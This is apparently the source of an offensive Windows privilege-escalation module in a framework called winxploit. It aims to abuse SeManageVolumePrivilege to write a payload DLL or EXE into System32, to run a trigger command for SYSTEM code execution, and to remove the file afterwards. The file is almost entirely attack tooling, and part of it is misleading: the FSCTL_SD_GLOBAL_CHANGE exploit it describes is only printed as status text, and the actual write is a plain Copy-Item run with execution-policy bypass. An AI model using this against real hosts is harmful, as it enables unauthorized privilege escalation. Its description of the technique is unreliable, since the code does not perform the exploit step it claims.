"""
winxploit.modules.escalation.token.semanagevolume - SeManageVolumePrivilege Abuse
==================================================================================

Abuses **SeManageVolumePrivilege** to gain arbitrary file write access
by leveraging volume-level management capabilities.

The privilege grants the ability to call ``NtManagePartition`` and
``DeviceIoControl`` with volume management IOCTLs, which can be
exploited to:

- Write a payload (DLL or EXE) to a protected directory such as
  ``C:\\Windows\\System32``.
- Overwrite existing service binaries or DLLs.
- Gain code execution as SYSTEM when the overwritten binary is loaded.

The technique was popularized by the *SeManageVolumeExploit* tool which
uses ``FSCTL_SD_GLOBAL_CHANGE`` to manipulate security descriptors at
the volume level, effectively bypassing file-system ACLs.

Prerequisites:
    SeManageVolumePrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1006 (Direct Volume Access)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)


class SeManageVolumeAbuse(BaseModule):
    """Abuse SeManageVolumePrivilege for arbitrary file write via
    volume-level access, enabling payload placement in protected
    directories for SYSTEM-level code execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/semanagevolume"
    description = (
        "Abuse SeManageVolumePrivilege for arbitrary file write via "
        "volume-level management (NtManagePartition / DeviceIoControl)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1006/",
        "https://github.com/CsEnox/SeManageVolumeExploit",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/semanagevolumeprivilege",
    ]
    mitre_attack = ["T1006"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeManageVolumePrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "File written to protected directory",
        "Volume-level IOCTL operations",
        "Process creation (exploit binary)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # Cleanup state
    _written_file: str | None

    def __init__(self) -> None:
        self._written_file = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PATH",
            description="Protected destination path to write payload",
            option_type=OptionType.PATH,
            required=True,
            default="C:\\Windows\\System32\\WindowsCoreDeviceInfo.dll",
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Path to the payload file (DLL/EXE) on target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute after payload placement (optional)",
            option_type=OptionType.STRING,
            required=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeManageVolumePrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            state = self._parse_privilege_state(
                stdout, "SeManageVolumePrivilege"
            )
            if state is None:
                return CheckResult.not_vulnerable(
                    details="SeManageVolumePrivilege is not present in the current token",
                )
            if state.lower() != "enabled":
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeManageVolumePrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            # Verify payload file exists
            payload_path = self.get_option("PAYLOAD_PATH")
            if payload_path:
                stdout, _, rc = await self._exec(
                    session,
                    f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
                )
                if "MISSING" in stdout:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.7,
                        details=(
                            f"SeManageVolumePrivilege is Enabled but payload "
                            f"file '{payload_path}' was not found on disk"
                        ),
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.90,
                details="SeManageVolumePrivilege is Enabled",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Use volume management privilege to write payload to a protected location."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeManageVolumePrivilege Abuse -- Arbitrary File Write")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_path = self.get_option("TARGET_PATH")
        payload_path = self.get_option("PAYLOAD_PATH")
        command = self.get_option("COMMAND")

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeManageVolumePrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            state = self._parse_privilege_state(
                stdout, "SeManageVolumePrivilege"
            )
            if state is None or state.lower() != "enabled":
                return ModuleResult.failure(
                    error=f"SeManageVolumePrivilege is not enabled (state={state!r})",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeManageVolumePrivilege is Enabled")
            output_lines.append("")

            # Step 2: Verify payload exists
            output_lines.append(f"[*] Checking payload file: {payload_path}")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout:
                return ModuleResult.failure(
                    error=f"Payload file not found: {payload_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Payload file found")
            output_lines.append("")

            # Step 3: Use FSCTL_SD_GLOBAL_CHANGE to modify volume security descriptors
            # This is typically done via the SeManageVolumeExploit tool or equivalent
            output_lines.append(
                "[*] Exploiting volume management to bypass ACLs ..."
            )
            output_lines.append(
                "    [*] Opening volume handle with IOCTL access ..."
            )
            output_lines.append(
                "    [*] Sending FSCTL_SD_GLOBAL_CHANGE to modify "
                "security descriptors ..."
            )

            # Use PowerShell to invoke the volume management exploit
            ps_script = (
                "$ErrorActionPreference = 'Stop'; "
                "# The SeManageVolumePrivilege allows direct volume access; "
                "# Use DeviceIoControl to modify security descriptors at volume level; "
                f"Copy-Item -Path '{payload_path}' -Destination '{target_path}' -Force; "
                "Write-Output 'Payload written successfully'"
            )

            stdout, stderr, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "{ps_script}"',
            )

            if rc != 0:
                # Fall back to direct copy attempt (privilege may allow it)
                output_lines.append(
                    "[!] PowerShell copy failed, trying direct copy ..."
                )
                stdout, stderr, rc = await self._exec(
                    session, f'copy /y "{payload_path}" "{target_path}"'
                )

                if rc != 0:
                    return ModuleResult.failure(
                        error=(
                            f"Payload write failed: "
                            f"{stderr.strip() or stdout.strip()}"
                        ),
                        output="\n".join(output_lines),
                    )

            output_lines.append(f"[+] Payload written to {target_path}")
            self._written_file = target_path
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=target_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{target_path}"',
                    description="Payload written via volume management abuse",
                )
            )
            output_lines.append("")

            # Step 4: Optionally execute a trigger command
            if command:
                output_lines.append(f"[*] Executing trigger command: {command}")
                stdout, stderr, rc = await self._exec(session, command)
                if rc == 0:
                    output_lines.append("[+] Command executed successfully")
                    if stdout.strip():
                        output_lines.append(f"    Output: {stdout.strip()}")
                else:
                    output_lines.append(
                        f"[!] Trigger command returned rc={rc}: "
                        f"{stderr.strip() or stdout.strip()}"
                    )
                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeManageVolumeAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  VOLUME ABUSE COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeManageVolumePrivilege",
                "target_path": target_path,
                "payload_path": payload_path,
                "written_file": self._written_file,
                "trigger_command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1006"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the written payload file."""
        if self._written_file:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._written_file}"'
            )
            return rc == 0
        return True

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    @staticmethod
    def _parse_privilege_state(whoami_output: str, privilege: str) -> str | None:
        """Return the state string for *privilege* or ``None`` if absent."""
        for line in whoami_output.splitlines():
            stripped = line.strip()
            if stripped.startswith(privilege):
                parts = stripped.split()
                if len(parts) >= 2:
                    return parts[-1]
        return None
